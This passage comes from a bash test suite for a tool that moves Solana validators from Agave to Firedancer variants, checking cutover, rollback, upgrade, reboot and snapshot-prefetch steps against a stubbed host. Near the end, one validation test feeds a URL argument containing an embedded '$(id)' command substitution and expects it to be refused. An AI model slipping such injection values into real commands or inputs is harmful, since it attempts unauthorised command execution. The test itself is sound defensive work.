  assert_contains "$(STUB_RESPONSES=$WORK/fd-glibc.responses reawaken "${base_args[@]}")" "glibc 2.35 is older than the 2.38"

  sed 's/5eykt4UsFv8P8NJdTREpY1vzqKqZKvdpKuc147dw2N9d/4uhcVJyU9pJkvQyS88uRDiswHXSCkY3zQawwpjk2NsNY/' \
    "$WORK/fd-hexis.responses" > "$WORK/fd-testnet.responses"
  it "refuses a testnet validator"
  assert_contains "$(STUB_RESPONSES=$WORK/fd-testnet.responses reawaken "${base_args[@]}")" "mainnet only"

  it "refuses Concorde tables with no [arb] table"
  assert_contains "$(STUB_RESPONSES=$WORK/fd-hexis.responses reawaken stage --host 1.2.3.4 --ssh-key "$WORK/key" \
    --concorde-tables "$WORK/id.json" --dry-run)" "refusing to guess"

  it "refuses a signer flag pair that contradicts itself"
  assert_contains "$(reawaken stage --host 1.2.3.4 --ssh-key "$WORK/key" --hexis-signer "$WORK/signer.json" --generate-signer)" \
    "either --hexis-signer or --generate-signer"

  it "requires a mode"
  assert_contains "$(reawaken --host 1.2.3.4)" "First argument must be"

  # --- cutover / rollback ---
  it "cutover refuses a host with nothing staged"
  assert_contains "$(STUB_RESPONSES=$WORK/fd-hexis.responses reawaken cutover --host 1.2.3.4 --ssh-key "$WORK/key" --dry-run)" \
    "is not staged"

  fd_host "$WORK/fd-staged.responses" "fd_unit=yes\nfd_config=yes\nfd_signer=yes\nfd_release=v26.10.8+concorde.4" "${KV}${JITO}${HEXIS}"
  out="$(STUB_RESPONSES=$WORK/fd-staged.responses reawaken cutover --host 1.2.3.4 --ssh-key "$WORK/key" --dry-run)"

  it "cutover waits for a restart window before stopping Agave"
  assert_contains "$out" "wait for a restart window (min-idle-time 90m, max-delinquent-stake 5%)"

  it "and takes a shorter one when asked"
  assert_contains "$(STUB_RESPONSES=$WORK/fd-staged.responses reawaken cutover --host 1.2.3.4 --ssh-key "$WORK/key" --dry-run --min-idle-time 30)" \
    "wait for a restart window (min-idle-time 30m, max-delinquent-stake 5%)"

  it "cutover disables the Agave unit so a reboot cannot bring it back"
  assert_contains "$out" "systemctl stop sol; systemctl disable sol"

  it "cutover fetches the full snapshot from the mirror before anything stops"
  assert_contains "$out" "pre-download the full snapshot from https://snapshots.chimpions.art/mainnet, then https://snapshots.avorio.network/mainnet-beta into /mnt/ledger/firedancer/snapshots"

  it "and not at all with --no-snapshot-prefetch"
  assert_not_contains "$(STUB_RESPONSES=$WORK/fd-staged.responses reawaken cutover --host 1.2.3.4 --ssh-key "$WORK/key" --dry-run --no-snapshot-prefetch)" "pre-download"

  it "cutover declares the restart to perch, with room for a reboot and a snapshot download"
  assert_contains "$out" "perch maint restart 2h, if the host runs perch"

  it "cutover takes the dead RPC endpoint out of perch"
  assert_contains "$out" "drop this host's own RPC from perch's endpoints, if the host runs perch"

  it "and does so before Firedancer starts, so a reboot leaves nothing to come back for"
  assert_order "$out" "drop this host's own RPC from perch's endpoints" "systemctl start firedancer"

  it "cutover makes room for the 1 GiB pages before the start"
  assert_order "$out" "drop the page cache and compact memory" "systemctl start firedancer"
  assert_order "$out" "point perch at Firedancer's metrics" "systemctl start firedancer"

  it "the dry run says a reboot may be offered"
  assert_contains "$out" "offer to reboot, then wait for Firedancer to come up"

  # --- a real cutover against the stub: order of the steps, and the reboot ---
  # cut_run <name> <facts> <script responses> <stdin> args... -> $WORK/<name>.{out,scripts}, status in $cut_rc
  cut_run() {
    local name="$1" facts="$2" scripts="$3" input="$4"; shift 4
    fd_host "$WORK/$name.host" "fd_unit=yes\nfd_config=yes\nfd_signer=yes\nfd_release=v26.10.8+concorde.4\nhp1g_total=0\nuptime_days=12\nboot_id=boot-old${facts:+\\n}${facts}" "${KV}${JITO}${HEXIS}"
    {
      printf '%s\n' '*firedancer mem*|  Total Memory Locked      189 GiB + 644 MiB\n  Required Gigantic Pages  183'
      printf '%s\n' '*is-active firedancer*|active'
      cat "$WORK/$name.host"
    } > "$WORK/$name.responses"
    printf '%b' "$scripts" > "$WORK/$name.script-responses"
    : > "$WORK/$name.scripts"
    printf '%b' "$input" | STUB_RESPONSES="$WORK/$name.responses" STUB_SCRIPT_RESPONSES="$WORK/$name.script-responses" \
      STUB_SCRIPT_LOG="$WORK/$name.scripts" SUDO_PASS=pw REBOOT_POLL_SECONDS=0 \
      reawaken cutover --host 1.2.3.4 --ssh-key "$WORK/key" --now ${cut_prefetch[@]+"${cut_prefetch[@]}"} "$@" > "$WORK/$name.out"
    cut_rc=$?
  }
  cut_prefetch=(--no-snapshot-prefetch)

  cut_run plain "" "" "" --yes
  it "a cutover that finds its pages completes without a reboot"
  assert_eq "$cut_rc" "0"
  assert_contains "$(cat "$WORK/plain.out")" "cutover complete"
  assert_not_contains "$(cat "$WORK/plain.scripts")" "systemctl reboot"

  it "the script on the host deals with perch before it starts Firedancer"
  assert_order "$(cat "$WORK/plain.scripts")" 'perch_cfg="/home/sol/perch/config.toml"' "systemctl start firedancer"

  it "and frees and compacts memory before it starts Firedancer"
  assert_order "$(cat "$WORK/plain.scripts")" "compact_memory" "systemctl start firedancer"

  it "and points perch at Firedancer's own metrics before it starts"
  assert_order "$(cat "$WORK/plain.scripts")" 'perch_fd_config="/home/sol/firedancer/config.toml"; perch_fd_min="1.6.0"' "systemctl start firedancer"

  it "and stops Agave before any of that"
  assert_order "$(cat "$WORK/plain.scripts")" "systemctl stop sol" 'perch_cfg="/home/sol/perch/config.toml"'

  # --- the pre-download did not leave a snapshot: ask again before stopping ---
  cut_prefetch=()
  MIRROR_DOWN='*PF_MIRROR=*|snapshot pre-download: https://snapshots.avorio.network/mainnet-beta did not answer — skipped\n'
  cut_run mirror-no "" "$MIRROR_DOWN" 'yes\nno\n'
  it "a cutover whose pre-download failed says why and asks again"
  assert_contains "$(cat "$WORK/mirror-no.out")" "The full snapshot was not pre-downloaded: https://snapshots.avorio.network/mainnet-beta did not answer — skipped"
  assert_contains "$(cat "$WORK/mirror-no.out")" "about an hour instead of a few minutes"

  it "and changes nothing when the answer is no"
  assert_eq "$cut_rc" "0"
  assert_contains "$(cat "$WORK/mirror-no.out")" "Nothing changed"
  assert_not_contains "$(cat "$WORK/mirror-no.scripts")" "systemctl stop sol"

  cut_run mirror-yes "" "$MIRROR_DOWN" 'yes\nyes\n'
  it "and goes on when the answer is yes"
  assert_eq "$cut_rc" "0"
  assert_contains "$(cat "$WORK/mirror-yes.scripts")" "systemctl stop sol"
  assert_contains "$(cat "$WORK/mirror-yes.out")" "cutover complete"

  cut_run mirror-assume "" "$MIRROR_DOWN" "" --yes
  it "--yes goes on without asking, and still says the restart will be the long one"
  assert_eq "$cut_rc" "0"
  assert_contains "$(cat "$WORK/mirror-assume.out")" "The full snapshot was not pre-downloaded"
  assert_contains "$(cat "$WORK/mirror-assume.out")" "cutover complete"

  cut_run mirror-silent "" '*PF_MIRROR=*|\n' 'yes\nno\n'
  it "a pre-download that reports nothing counts as failed"
  assert_contains "$(cat "$WORK/mirror-silent.out")" "did not report a result"
  assert_not_contains "$(cat "$WORK/mirror-silent.scripts")" "systemctl stop sol"

  for pf_ok in "the full snapshot at slot 300 is already on disk — nothing to fetch" \
               "Agave already holds the full snapshot at slot 300 — it is handed over instead" \
               "snapshot-300-Hash.tar.zst is in /mnt/ledger/firedancer/snapshots"; do
    cut_run mirror-ok "" "*PF_MIRROR=*|snapshot pre-download: ${pf_ok}\n" 'yes\n'
    it "no second question when the pre-download says: ${pf_ok}"
    assert_eq "$cut_rc" "0"
    assert_not_contains "$(cat "$WORK/mirror-ok.out")" "was not pre-downloaded"
    assert_contains "$(cat "$WORK/mirror-ok.out")" "cutover complete"
  done
  cut_prefetch=(--no-snapshot-prefetch)

  NEEDS_REBOOT='*systemctl start firedancer*|@exit 42\n'
  cut_run reboot-yes "" "$NEEDS_REBOOT" "" --yes
  printf '%s\n' '*cat /proc/sys/kernel/random/boot_id*|boot-new' > "$WORK/boot-new"
  cat "$WORK/boot-new" "$WORK/reboot-yes.responses" > "$WORK/reboot-back.responses"
  rb_out="$(STUB_RESPONSES="$WORK/reboot-back.responses" STUB_SCRIPT_RESPONSES="$WORK/reboot-yes.script-responses" \
        STUB_SCRIPT_LOG="$WORK/reboot-back.scripts" SUDO_PASS=pw REBOOT_POLL_SECONDS=0 \
        reawaken cutover --host 1.2.3.4 --ssh-key "$WORK/key" --now --no-snapshot-prefetch --yes)"; rc=$?
  it "when the pages cannot be reserved, cutover reboots the host and waits for Firedancer"
  assert_eq "$rc" "0"
  assert_contains "$rb_out" "could not reserve its 1 GiB pages"
  assert_contains "$(cat "$WORK/reboot-back.scripts")" "systemctl reboot"
  assert_contains "$rb_out" "firedancer.service started after the reboot"
  assert_contains "$rb_out" "cutover complete"

  it "a host that does not come back is reported, not waited on forever"
  assert_eq "$cut_rc" "1"
  assert_contains "$(cat "$WORK/reboot-yes.out")" "has not come back"
  assert_not_contains "$(cat "$WORK/reboot-yes.out")" "cutover complete"

  cut_run reboot-no "" "$NEEDS_REBOOT" "yes\nno\n"
  it "the reboot is asked for, and declining it reboots nothing"
  assert_eq "$cut_rc" "1"
  assert_contains "$(cat "$WORK/reboot-no.out")" "Not rebooted"
  assert_not_contains "$(cat "$WORK/reboot-no.scripts")" "systemctl reboot"

  it "declining says nothing needs to be run after the reboot, and how to go back"
  assert_contains "$(cat "$WORK/reboot-no.out")" "nothing needs to be run afterwards"
  assert_contains "$(cat "$WORK/reboot-no.out")" "Or go back to Hexis Agave: ./system.sh hexis --host 1.2.3.4"

  cut_run other-failure "" '*systemctl start firedancer*|@exit 1\n' "" --yes
  it "any other start failure stops there and offers no reboot"
  assert_eq "$cut_rc" "1"
  assert_not_contains "$(cat "$WORK/other-failure.out")" "Reboot"
  assert_not_contains "$(cat "$WORK/other-failure.scripts")" "systemctl reboot"

  # --- huge-page outlook in status ---
  hp_status() {   # <facts> -> status output
    fd_host "$WORK/hp.host" "fd_unit=yes\nfd_config=yes\nfd_signer=yes\n$1" "${KV}${JITO}${HEXIS}"
    { printf '%s\n' '*firedancer mem*|  Total Memory Locked      189 GiB\n  Required Gigantic Pages  183'; cat "$WORK/hp.host"; } > "$WORK/hp.responses"
    STUB_RESPONSES="$WORK/hp.responses" reawaken status --host 1.2.3.4 --ssh-key "$WORK/key"
  }
  it "status says a long-running host should expect the reboot"
  assert_contains "$(hp_status "hp1g_total=0\nuptime_days=12")" "183 one-GiB pages needed, 0 reserved. Up 12 day(s): expect cutover to need a reboot"

  it "status says no reboot is needed when the pages are already reserved"
  assert_contains "$(hp_status "hp1g_total=183\nuptime_days=12")" "183 already reserved — no reboot needed"

  it "status says a host booted today usually finds them"
  assert_contains "$(hp_status "hp1g_total=0\nuptime_days=0")" "Booted today"

  it "status on a running Firedancer says the pages are in use"
  assert_contains "$(hp_status "hp1g_total=183\nuptime_days=3\nfd_active=active")" "held by the running Firedancer"

  it "cutover hands Agave's newest snapshot to Firedancer"
  assert_contains "$out" "seed /mnt/ledger/firedancer/snapshots with the newest snapshot in /mnt/ledger"

  it "cutover carries the vote history into Firedancer's base directory"
  assert_contains "$out" "copy vote_history-UNSTAKEDpk.bin from /mnt/ledger to /mnt/ledger/firedancer; move any other identity's aside"

  it "cutover leaves jag-snap alone on a host that never ran it"
  assert_not_contains "$out" "jag-snap"

  # A host whose Agave advertises its RPC through the jag-snap proxy
  JAG="    --public-rpc-address 1.2.3.4:18899 ${L}"
  fd_host "$WORK/fd-jag.responses" "fd_unit=yes\nfd_config=yes\nfd_signer=yes" "${KV}${JITO}${HEXIS}${JAG}"

  it "the plan says jag-snap goes away at cutover"
  assert_contains "$(STUB_RESPONSES=$WORK/fd-jag.responses reawaken "${base_args[@]}")" "jag-snap:       retired at cutover"

  it "cutover retires jag-snap, which has nothing to serve on Firedancer"
  assert_contains "$(STUB_RESPONSES=$WORK/fd-jag.responses reawaken cutover --host 1.2.3.4 --ssh-key "$WORK/key" --dry-run)" \
    "stop the jag-snap container and close 18899/tcp"

  fd_host "$WORK/fd-jag-live.responses" "fd_unit=yes\nfd_config=yes\nfd_active=active\nagave_active=inactive" "${KV}${JITO}${HEXIS}${JAG}"
  it "rollback brings jag-snap back with Agave"
  assert_contains "$(STUB_RESPONSES=$WORK/fd-jag-live.responses reawaken rollback --host 1.2.3.4 --ssh-key "$WORK/key" --dry-run)" \
    "start the jag-snap container and reopen 18899/tcp"

  out="$(STUB_RESPONSES=$WORK/fd-jag-live.responses reawaken cutover --host 1.2.3.4 --ssh-key "$WORK/key" --dry-run)"

  it "the plan shows which key the identity symlink resolves to"
  plan="$(STUB_RESPONSES=$WORK/fd-jag.responses reawaken "${base_args[@]}")"
  assert_contains "$plan" "Identity:       /home/sol/identity.json -> /home/sol/unstaked_identity.json  UNSTAKEDpk"

  it "and the authorized voter's pubkey next to it"
  assert_contains "$plan" "Auth voter:     /home/sol/staked_identity.json  STAKEDpk"

  it "cutover says which identity Firedancer starts with"
  assert_contains "$(STUB_RESPONSES=$WORK/fd-jag.responses reawaken cutover --host 1.2.3.4 --ssh-key "$WORK/key" --dry-run)" \
    "identity /home/sol/identity.json -> /home/sol/unstaked_identity.json  UNSTAKEDpk"

  it "cutover on a host already on Firedancer still retires jag-snap"
  assert_contains "$out" "stop the jag-snap container and close 18899/tcp, if still up"

  it "and does not stop or start a validator there"
  assert_not_contains "$out" "systemctl"

  out="$(STUB_RESPONSES=$WORK/fd-staged.responses reawaken cutover --host 1.2.3.4 --ssh-key "$WORK/key" --dry-run --now)"

  it "cutover --now skips the restart window"
  assert_not_contains "$out" "wait for a restart window"

  it "rollback does nothing while Agave is the one running"
  assert_contains "$(STUB_RESPONSES=$WORK/fd-staged.responses reawaken rollback --host 1.2.3.4 --ssh-key "$WORK/key" --dry-run)" \
    "already running"

  fd_host "$WORK/fd-live.responses" "fd_unit=yes\nfd_config=yes\nfd_active=active\nagave_active=inactive" "${KV}${JITO}${HEXIS}"
  out="$(STUB_RESPONSES=$WORK/fd-live.responses reawaken rollback --host 1.2.3.4 --ssh-key "$WORK/key" --dry-run)"

  # --- unit: bring an existing host's unit and pre-start step up to date ---
  unit_out="$(STUB_RESPONSES=$WORK/fd-live.responses reawaken unit --host 1.2.3.4 --ssh-key "$WORK/key" --dry-run)"
  it "unit shows the new firedancer.service and the pre-start step, and restarts nothing"
  assert_contains "$unit_out" "[DRY RUN] install ${FD_PREFETCH_SCRIPT}: before each start, fetch the full snapshot from ${FD_SNAPSHOT_MIRROR//,/, then } into /mnt/ledger/firedancer/snapshots"
  assert_contains "$unit_out" "ExecStartPre=-${FD_PREFETCH_SCRIPT}"
  assert_contains "$unit_out" "Firedancer is not restarted"

  it "unit says package upgrades will no longer restart the validator"
  assert_contains "$unit_out" "[DRY RUN] write ${NEEDRESTART_FILE}: package upgrades do not restart the validator"

  : > "$WORK/unit.scripts"
  unit_out="$(STUB_RESPONSES=$WORK/fd-live.responses STUB_SCRIPT_LOG="$WORK/unit.scripts" SUDO_PASS=pw \
      reawaken unit --host 1.2.3.4 --ssh-key "$WORK/key")"; rc=$?
  it "unit installs the script as root's, then the unit, then reloads systemd"
  assert_eq "$rc" "0"
  assert_order "$(cat "$WORK/unit.scripts")" "chown root:root ${FD_PREFETCH_SCRIPT}.new" "cat > /etc/systemd/system/firedancer.service"
  assert_order "$(cat "$WORK/unit.scripts")" "cat > /etc/systemd/system/firedancer.service" "systemctl daemon-reload"
  assert_contains "$(cat "$WORK/unit.scripts")" 'PF_TO="/mnt/ledger/firedancer/snapshots"'

  it "unit keeps package upgrades from restarting Firedancer"
  assert_contains "$(cat "$WORK/unit.scripts")" "cat > ${NEEDRESTART_FILE}"
  assert_contains "$(cat "$WORK/unit.scripts")" '$nrconf{override_rc}{qr(^(sol|firedancer)\.service$)} = 0;'

  it "and never stops, starts or restarts a validator"
  assert_eq "$(grep -cE 'systemctl (stop|start|restart|try-restart|enable|disable)' "$WORK/unit.scripts")" "0"

  : > "$WORK/unit.scripts"
  STUB_RESPONSES=$WORK/fd-live.responses STUB_SCRIPT_LOG="$WORK/unit.scripts" SUDO_PASS=pw \
      reawaken unit --host 1.2.3.4 --ssh-key "$WORK/key" --no-snapshot-prefetch >/dev/null
  it "unit --no-snapshot-prefetch takes the pre-start step out again"
  assert_contains "$(cat "$WORK/unit.scripts")" "rm -f ${FD_PREFETCH_SCRIPT}"
  assert_not_contains "$(cat "$WORK/unit.scripts")" "ExecStartPre=-"

  unit_out="$(STUB_RESPONSES=$WORK/fd-hexis.responses reawaken unit --host 1.2.3.4 --ssh-key "$WORK/key" --dry-run)"; rc=$?
  it "unit refuses a host where Firedancer was never staged"
  assert_eq "$rc" "1"
  assert_contains "$unit_out" "Firedancer is not staged"

  it "rollback releases Firedancer's huge pages before Agave starts"
  assert_contains "$out" "firedancer configure fini all"

  live_cut="$(STUB_RESPONSES=$WORK/fd-live.responses reawaken cutover --host 1.2.3.4 --ssh-key "$WORK/key" --dry-run)"
  it "cutover on a host already on Firedancer still points perch at its metrics"
  assert_contains "$live_cut" "nothing to cut over"
  assert_contains "$live_cut" "[DRY RUN] point perch at Firedancer's metrics, if the host runs perch 1.6.0 or newer"

  it "rollback stops perch reading Firedancer's metrics"
  assert_contains "$out" "[DRY RUN] stop perch reading Firedancer's metrics, if it was"

  it "rollback re-enables the Agave unit"
  assert_contains "$out" "systemctl enable sol; systemctl start sol"

  # --- upgrade: a host already on Firedancer -----------------------------------
  up=(upgrade --host 1.2.3.4 --ssh-key "$WORK/key" --concorde-tables "$T" --dry-run)
  fd_host "$WORK/fd-up.responses" "fd_unit=yes\nfd_config=yes\nfd_signer=yes\nfd_active=active\nfd_enabled=enabled\nagave_active=inactive\nfd_release=v1+concorde.1\nfd_version=1.0" "${KV}${JITO}${HEXIS}"
  printf '%s\n' '*test -x /home/sol/firedancer/releases/v0+concorde.9/firedancer*|yes' '*cat /home/sol/firedancer/.previous-release*|v0+concorde.9' >> "$WORK/fd-up.responses"
  out="$(STUB_RESPONSES=$WORK/fd-up.responses reawaken "${up[@]}" --fd-tag v2+concorde.1)"

  it "staging a release writes a unit that fetches the snapshot from the mirror before a start"
  assert_contains "$out" "ExecStartPre=-${FD_PREFETCH_SCRIPT}"
  assert_contains "$out" "[DRY RUN] ${FD_PREFETCH_SCRIPT}: before each start, fetch the full snapshot from ${FD_SNAPSHOT_MIRROR//,/, then }"

  it "and with --no-snapshot-prefetch it does not"
  assert_not_contains "$(STUB_RESPONSES=$WORK/fd-up.responses reawaken "${up[@]}" --fd-tag v2+concorde.1 --no-snapshot-prefetch)" "snapshot-prefetch"

  it "upgrade names the release it leaves and the one it moves to"
  assert_contains "$out" "Firedancer v1+concorde.1 -> v2+concorde.1"

  it "upgrade waits for a window with the binary that is running, not the new one"
  assert_contains "$out" "/home/sol/firedancer/releases/v1+concorde.1/firedancer wait --min-idle-seconds 1200"

  it "upgrade fetches the full snapshot from the mirror before the restart"
  assert_contains "$out" "pre-download the full snapshot from https://snapshots.chimpions.art/mainnet, then https://snapshots.avorio.network/mainnet-beta into /mnt/ledger/firedancer/snapshots"

  it "upgrade declares the restart to perch"
  assert_contains "$out" "perch maint restart 2h, if the host runs perch"

  it "upgrade restarts Firedancer onto the new release"
  assert_contains "$out" "systemctl stop firedancer, then start it once its processes are gone (onto v2+concorde.1)"

  it "upgrade never touches the Agave unit"
  assert_not_contains "$out" "systemctl stop sol"

  it "every connection sends keepalives, so one dropped for being idle during the wait ends instead of hanging"
  assert_contains "$(SSH_HOST=1.2.3.4 SSH_KEY=$WORK/key SOL_USER=sol ADMIN_USER=monarch; remote_init; echo "${SSH_OPTS[*]}")" "-o ServerAliveInterval=15 -o ServerAliveCountMax=4"

  it "upgrade --now skips the wait"
  assert_not_contains "$(STUB_RESPONSES=$WORK/fd-up.responses reawaken "${up[@]}" --fd-tag v2+concorde.1 --now)" "wait --min-idle-seconds"

  out="$(STUB_RESPONSES=$WORK/fd-up.responses reawaken upgrade --host 1.2.3.4 --ssh-key "$WORK/key" --dry-run --previous)"

  it "upgrade --previous goes back to the release recorded before the last switch"
  assert_contains "$out" "point /home/sol/firedancer/firedancer at releases/v0+concorde.9/firedancer"

  it "and checks the config against that older binary first"
  assert_contains "$out" "check /home/sol/firedancer/config.toml with /home/sol/firedancer/releases/v0+concorde.9/firedancer mem"

  it "and restarts onto it"
  assert_contains "$out" "systemctl stop firedancer, then start it once its processes are gone (onto v0+concorde.9)"

  fd_host "$WORK/fd-up-noprev.responses" "fd_unit=yes\nfd_config=yes\nfd_active=active\nfd_enabled=enabled\nagave_active=inactive\nfd_release=v1+concorde.1" "${KV}${JITO}${HEXIS}"
  it "upgrade --previous refuses when no earlier release was recorded"
  assert_contains "$(STUB_RESPONSES=$WORK/fd-up-noprev.responses reawaken upgrade --host 1.2.3.4 --ssh-key "$WORK/key" --dry-run --previous 2>&1 || true)" \
    "nothing to go back to"

  it "upgrade refuses on a host where Agave is still the one running"
  assert_contains "$(STUB_RESPONSES=$WORK/fd-staged.responses reawaken "${up[@]}" --fd-tag v2+concorde.1 2>&1 || true)" \
    "upgrade is for a host already on Firedancer"

  it "upgrade refuses on a host with no Firedancer at all"
  assert_contains "$(STUB_RESPONSES=$WORK/fd-jag.responses reawaken "${up[@]}" --fd-tag v2+concorde.1 2>&1 || true)" \
    "Firedancer is not installed"

  it "upgrade needs to be told which release"
  assert_contains "$(STUB_RESPONSES=$WORK/fd-up.responses reawaken "${up[@]}" 2>&1 || true)" "upgrade needs the release to move to"

  it "--previous and a release cannot be given together"
  assert_contains "$(STUB_RESPONSES=$WORK/fd-up.responses reawaken "${up[@]}" --previous --fd-tag v2+concorde.1 2>&1 || true)" "not both"

  it "--previous is refused outside upgrade"
  assert_contains "$(STUB_RESPONSES=$WORK/fd-up.responses reawaken stage --host 1.2.3.4 --ssh-key "$WORK/key" --dry-run --previous 2>&1 || true)" \
    "--previous only goes with 'upgrade'"

  it "cutover does nothing when Firedancer is already the one running"
  assert_contains "$(STUB_RESPONSES=$WORK/fd-live.responses reawaken cutover --host 1.2.3.4 --ssh-key "$WORK/key" --dry-run)" \
    "already running"

  it "status reports which client is running"
  assert_contains "$(STUB_RESPONSES=$WORK/fd-live.responses reawaken status --host 1.2.3.4 --ssh-key "$WORK/key")" \
    "Running now: Firedancer (firedancer.service)"

  # --- vanilla Firedancer: the operator's own build, no Hexis parts ---
  up_args=(stage --host 1.2.3.4 --ssh-key "$WORK/key" --vanilla --fd-binary "$WORK/binary")
  out="$(STUB_RESPONSES=$WORK/fd-jito.responses reawaken "${up_args[@]}" --dry-run)"

  it "--vanilla stages vanilla Firedancer from a binary, with nothing fetched from Hexis"
  assert_contains "$out" "Plan for sol@1.2.3.4 (Jito -> vanilla Firedancer)"
  assert_not_contains "$out" "Fetching the Concorde config tables"

  it "its config has no arb table and no signer"
  assert_contains "$out" "# Generated by reawaken.sh — vanilla Firedancer."
  assert_not_contains "$out" "[arb]"
  assert_not_contains "$out" "signer_key_path"

  it "it carries the Jito settings over like the Concorde does"
  assert_contains "$out" 'url = "https://ny.mainnet.block-engine.jito.wtf"'
  assert_contains "$out" "commission_bps = 1000"
  assert_contains "$out" "alpenglow = true"

  it "metrics stay on loopback and no port is opened to Hexis"
  assert_contains "$out" 'prometheus_listen_address = "127.0.0.1"'
  assert_contains "$out" "Arb:            none — vanilla Firedancer. No signer, no Control port"
  assert_not_contains "$out" "188.40.61.182"

  it "RPC is off unless asked for, as on the Concorde"
  assert_contains "$(grep -A1 -F '[tiles.rpc]' <<<"$out")" "enabled = false"
  assert_contains "$(STUB_RESPONSES=$WORK/fd-jito.responses reawaken "${up_args[@]}" --dry-run --enable-rpc | grep -A1 -F '[tiles.rpc]')" "enabled = true"

  it "the unit says which Firedancer it is"
  assert_contains "$out" "Description=vanilla Firedancer"

  it "--vanilla with a Hexis release tag is refused, and says how to get a binary"
  out="$(reawaken stage --host 1.2.3.4 --ssh-key "$WORK/key" --vanilla --fd-tag 'v26.11.1+concorde.2')"
  assert_contains "$out" "Vanilla Firedancer has no prebuilt releases"
  assert_contains "$out" "--fd-binary <path>"

  it "--vanilla with an arb signer is refused"
  assert_contains "$(reawaken "${up_args[@]}" --hexis-signer "$WORK/signer.json")" "belong to the Hexis Concorde, not to --vanilla"
  assert_contains "$(reawaken "${up_args[@]}" --generate-signer)" "belong to the Hexis Concorde, not to --vanilla"

  it "vanilla is accepted on a cluster that is not mainnet, where the Concorde is not"
  sed 's/5eykt4UsFv8P8NJdTREpY1vzqKqZKvdpKuc147dw2N9d/4uhcVJyU9pJkvQyS88uRDiswHXSCkY3zQawwpjk2NsNY/' \
    "$WORK/fd-jito.responses" > "$WORK/fd-jito-testnet.responses"
  out="$(STUB_RESPONSES=$WORK/fd-jito-testnet.responses reawaken "${up_args[@]}" --dry-run --no-block-engine)"
  assert_contains "$out" "Plan for sol@1.2.3.4 (Jito -> vanilla Firedancer)"
  assert_contains "$out" 'expected_genesis_hash = "4uhcVJyU9pJkvQyS88uRDiswHXSCkY3zQawwpjk2NsNY"'
  assert_contains "$(STUB_RESPONSES=$WORK/fd-jito-testnet.responses reawaken stage --host 1.2.3.4 --ssh-key "$WORK/key" --concorde-tables "$T" --hexis-signer "$WORK/signer.json" --dry-run)" "mainnet only"

  it "there the mainnet snapshot mirror is not used unless one is named"
  assert_contains "$out" "no snapshot pre-download (the default mirror is mainnet's)"
  assert_not_contains "$out" "ExecStartPre=-${FD_PREFETCH_SCRIPT}"
  assert_contains "$(STUB_RESPONSES=$WORK/fd-jito-testnet.responses reawaken "${up_args[@]}" --dry-run --no-block-engine --snapshot-mirror https://snap.example/testnet)" "ExecStartPre=-${FD_PREFETCH_SCRIPT}"

  it "and Jito's mainnet tip programs are not assumed"
  assert_contains "$(STUB_RESPONSES=$WORK/fd-jito-testnet.responses reawaken "${up_args[@]}" --dry-run)" "does not name Jito's tip programs and upload authority for this cluster"

  it "a host whose config has no [arb] table is recognised as vanilla without the flag"
  fd_host "$WORK/fd-up-live.responses" 'agave_active=inactive\nagave_enabled=disabled\nfd_active=active\nfd_enabled=enabled\nfd_unit=yes\nfd_release=v26.11.0\nfd_config=yes\nfd_arb=no' "${KV}${JITO}"
  out="$(STUB_RESPONSES=$WORK/fd-up-live.responses reawaken upgrade --host 1.2.3.4 --ssh-key "$WORK/key" --fd-binary "$WORK/binary" --dry-run)"
  assert_contains "$out" "has no [arb] table: this host has vanilla Firedancer"
  assert_contains "$out" "# Generated by reawaken.sh — vanilla Firedancer."
  assert_not_contains "$out" "Fetching the Concorde config tables"

  it "naming a Hexis release there moves it to the Concorde instead"
  out="$(STUB_RESPONSES=$WORK/fd-up-live.responses reawaken upgrade --host 1.2.3.4 --ssh-key "$WORK/key" --fd-tag 'v26.11.1+concorde.2' --concorde-tables "$T" --hexis-signer "$WORK/signer.json" --dry-run)"
  assert_not_contains "$out" "this host has vanilla Firedancer"
  assert_contains "$out" "# Generated by reawaken.sh — Firedancer with the Hexis Concorde."

  it "a Concorde host is not mistaken for a vanilla one"
  fd_host "$WORK/fd-cc-live.responses" 'agave_active=inactive\nfd_active=active\nfd_enabled=enabled\nfd_unit=yes\nfd_release=v26.10.8+concorde.4\nfd_config=yes\nfd_arb=yes\nfd_signer=yes' "${KV}${JITO}"
  out="$(STUB_RESPONSES=$WORK/fd-cc-live.responses reawaken upgrade --host 1.2.3.4 --ssh-key "$WORK/key" --fd-binary "$WORK/binary" --concorde-tables "$T" --dry-run)"
  assert_not_contains "$out" "vanilla Firedancer"

  # --- FireBAM: Jito's Firedancer with BAM, the operator's own build ---
  bam_args=(stage --host 1.2.3.4 --ssh-key "$WORK/key" --bam --fd-binary "$WORK/binary")
  out="$(STUB_RESPONSES=$WORK/fd-jito.responses reawaken "${bam_args[@]}" --dry-run)"
  it "--bam stages FireBAM from a binary, with nothing fetched from Hexis"
  assert_contains "$out" "Plan for sol@1.2.3.4 (Jito -> FireBAM)"
  assert_contains "$out" "Build: FireBAM, from $WORK/binary"
  assert_not_contains "$out" "Fetching the Concorde config tables"
  it "its config is vanilla's with the BAM table beside the Block Engine's"
  assert_contains "$out" "# Generated by reawaken.sh — FireBAM (Firedancer with Jito BAM)."
  assert_contains "$(grep -A2 -F '[tiles.bam]' <<<"$out")" "enabled = true"
  assert_contains "$(grep -A2 -F '[tiles.bam]' <<<"$out")" 'url = "http://mainnet.bam.jito.wtf:50055"'
  assert_contains "$(grep -A2 -F '[tiles.bundle]' <<<"$out")" 'url = "https://ny.mainnet.block-engine.jito.wtf"'
  assert_not_contains "$out" "[arb]"
  assert_contains "$out" 'prometheus_listen_address = "127.0.0.1"'
  it "the plan names the node, where it came from and that only outbound TCP is used"
  assert_contains "$out" "BAM node:       http://mainnet.bam.jito.wtf:50055  (Jito's address for the cluster, which routes to the nearest node)"
  assert_contains "$out" "outbound TCP 50055-50056 only; nothing listens"
  assert_contains "$out" "Arb:            none — FireBAM has no Hexis arb"
  assert_contains "$out" "Description=FireBAM"
  it "--bam-url names another node, and gets FireBAM's port when it has none"
  assert_contains "$(STUB_RESPONSES=$WORK/fd-jito.responses reawaken "${bam_args[@]}" --bam-url http://fra.mainnet.bam.jito.wtf --dry-run)" 'url = "http://fra.mainnet.bam.jito.wtf:50055"'
  assert_contains "$(STUB_RESPONSES=$WORK/fd-jito.responses reawaken "${bam_args[@]}" --bam-url http://bam.example:6000 --dry-run)" 'url = "http://bam.example:6000"'
  assert_contains "$(STUB_RESPONSES=$WORK/fd-jito.responses reawaken "${bam_args[@]}" --bam-url 'http://x/$(id)' --dry-run || true)" "--bam-url must be http(s)://<host>[:port]"
  it "a Jito BAM host's node is carried over from validator.sh"
  fd_host "$WORK/fd-jitobam.responses" '' "${KV}${JITO}    --bam-url http://ams.mainnet.bam.jito.wtf ${L}"
